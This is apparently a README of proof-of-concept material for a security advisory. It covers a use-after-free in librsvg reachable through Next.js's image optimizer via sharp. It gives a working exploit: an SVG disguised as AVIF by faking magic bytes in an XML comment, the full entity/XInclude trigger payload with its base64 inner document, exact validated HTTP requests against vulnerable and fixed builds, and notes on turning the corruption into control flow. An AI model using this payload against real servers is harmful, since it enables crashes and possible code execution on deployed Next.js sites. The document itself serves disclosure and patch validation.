# GHSA-2464-fhr4-w9xw — PoC material

Files here are **not** run automatically. They are the exact bytes and requests that
were validated in this lab.

| file | what it is |
|---|---|
| `avif-uaf-5-long.svg` | the trigger payload (SVG disguised as AVIF, 5 duplicate-entity pairs, 200-byte inner value) |
| `avif-control.svg` | control: same `<!--ftypavif-->` prefix, no entities — must rasterize on both builds |
| `gen-payload.py` | regenerates both files (stdlib only) |

## 1. The minimal vulnerable call site (library language: JavaScript)

```js
// The sink. sharp() on any attacker-supplied buffer reaches libvips' SVG loader,
// i.e. librsvg, when libvips sniffs the buffer as SVG.
const sharp = require('sharp')
await sharp(attackerControlledBuffer)     // libvips -> librsvg -> UAF
  .resize(64)
  .toBuffer()
```

Next.js reaches it from `packages/next/src/server/image-optimizer.ts`
(`optimizeImage()`, called by `imageOptimizer()` for every `/_next/image` request
whose detected type is not in `BYPASS_TYPES`):

```js
const transformer = sharp(buffer, { limitInputPixels, sequentialRead })
  .timeout({ seconds: 7 })
  .rotate()
  .resize(width, undefined, { withoutEnlargement: true })
  .jpeg({ quality, mozjpeg: true })
const optimizedBuffer = await transformer.toBuffer()   // <-- throws on the UAF
```

## 2. Why a plain `.svg` does not reach it

`detectContentType(buffer)` types a buffer starting with `<?xml` or `<svg` as
`image/svg+xml`. That type is refused with 400 unless `images.dangerouslyAllowSVG`,
and is in `BYPASS_TYPES = [SVG, ICO, ICNS, BMP, JXL, HEIC]`, so it is returned
untouched and sharp is never called.

The AVIF magic check is the way in, because its first four bytes are wildcards:

```js
if ([0,0,0,0,0x66,0x74,0x79,0x70,0x61,0x76,0x69,0x66].every((b,i)=> !b || buffer[i]===b))
  return AVIF
```

An XML comment puts `ftypavif` at bytes 4..11:

```
<!--ftypavif--><!DOCTYPE svg [ ... ]><svg ...>
```

Next.js then types the document `image/avif` → not `image/svg*` (so
`dangerouslyAllowSVG` is never consulted, stock config works) → not in
`BYPASS_TYPES` → `optimizeImage()` → `sharp(buffer)` → librsvg.

No `<?xml ...?>` declaration may appear: librsvg rejects one that is not at byte 0.

## 3. The bug inside the document (RUSTSEC-2026-0305)

```xml
<!--ftypavif--><!DOCTYPE svg [
  <!ENTITY e0 '<xi:include xmlns:xi="http://www.w3.org/2001/XInclude"
      href="data:image/svg+xml;base64,PCFET0NUWVBFIHN2ZyBbPCFFTlRJVFkgZTAgIkFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFaIj5dPjxzdmcgeG1sbnM9Imh0dHA6Ly93d3cudzMub3JnLzIwMDAvc3ZnIi8+"
      parse="xml"/>'>
  ... e1 .. e4 identical with their own name ...
]>
<svg xmlns="http://www.w3.org/2000/svg" xmlns:xi="http://www.w3.org/2001/XInclude" width="1" height="1">&e0;&e1;&e2;&e3;&e4;
</svg>
```

The base64 decodes to
`<!DOCTYPE svg [<!ENTITY e0 "A…Z">]><svg xmlns="http://www.w3.org/2000/svg"/>`
(200-byte entity value). librsvg and libxml2 share one entity map; the recursive
XInclude redeclares `e0`, `entity_insert()` drops the old entry (whose `Drop`
calls `xmlFreeNode()`), and the outer `xmlCtxtParseEntity()` keeps using the freed
144-byte `xmlEntity`.

On this build the corruption surfaces as a parse abort
(`PCDATA invalid Char value 0`) instead of a clean crash; that is enough for a
reliable black-box oracle and it is what an exploit turns into control flow on a
non-PIE glibc node.

## 4. Exact requests (validated)

Vulnerable harness (next 15.5.21 + sharp 0.34.5 → libvips 1.2.4 / librsvg 2.61.2):

```
GET /_next/image?url=%2Favif-uaf-5-long.svg&w=64&q=75 HTTP/1.1
Host: 127.0.0.1:38877
```
→ `HTTP/1.1 200 OK`, `Content-Type: image/avif`, `Content-Length: 2586`,
body = the raw payload SVG (`<!--ftypavif--><!DOCTYPE svg [ …`).

```
GET /_next/image?url=%2Favif-control.svg&w=64&q=75 HTTP/1.1
Host: 127.0.0.1:38877
```
→ `HTTP/1.1 200 OK`, `Content-Type: image/jpeg`, `Content-Length: 321` (raster).

Fixed harness (next 15.5.28 + sharp 0.35.5 → libvips 1.3.4 / librsvg 2.63.2):

```
GET /_next/image?url=%2Favif-uaf-5-long.svg&w=64&q=75 HTTP/1.1
Host: 127.0.0.1:37803
```
→ `HTTP/1.1 200 OK`, `Content-Type: image/jpeg`, `Content-Length: 321` (raster).

The payload has to be served from the target itself (`public/…`), which is what the
harness does. Delivery through `images.remotePatterns` needs the attacker host to
be allowed; `data:` and protocol-relative URLs are rejected by the `url` allowlist.

## 5. Differential at the sharp level (no HTTP)

```
sharp 0.34.5 (vips 8.17.3 / rsvg 2.61.2):  sharp(buf).resize(64).avif().toBuffer()
  avif-uaf-5-long.svg -> ERR  Input buffer has corrupt header: glib: XML parse error:
                             Error domain 1 code 9 ... PCDATA invalid Char value 0
  avif-control.svg    -> OK   458 B
sharp 0.35.5 (vips 8.18.7 / rsvg 2.63.2):
  avif-uaf-5-long.svg -> OK   464 B
  avif-control.svg    -> OK   464 B
```

Note the payload set from the public PoC was tuned for librsvg 2.62.91
(sharp 0.35.4), where `avif-uaf-5.svg` (inner value `"R"`) is enough. On librsvg
2.61.2 (sharp 0.34.5, i.e. what next 15.5.21 installs) only the long-value variant
fires; the short one rasterizes.
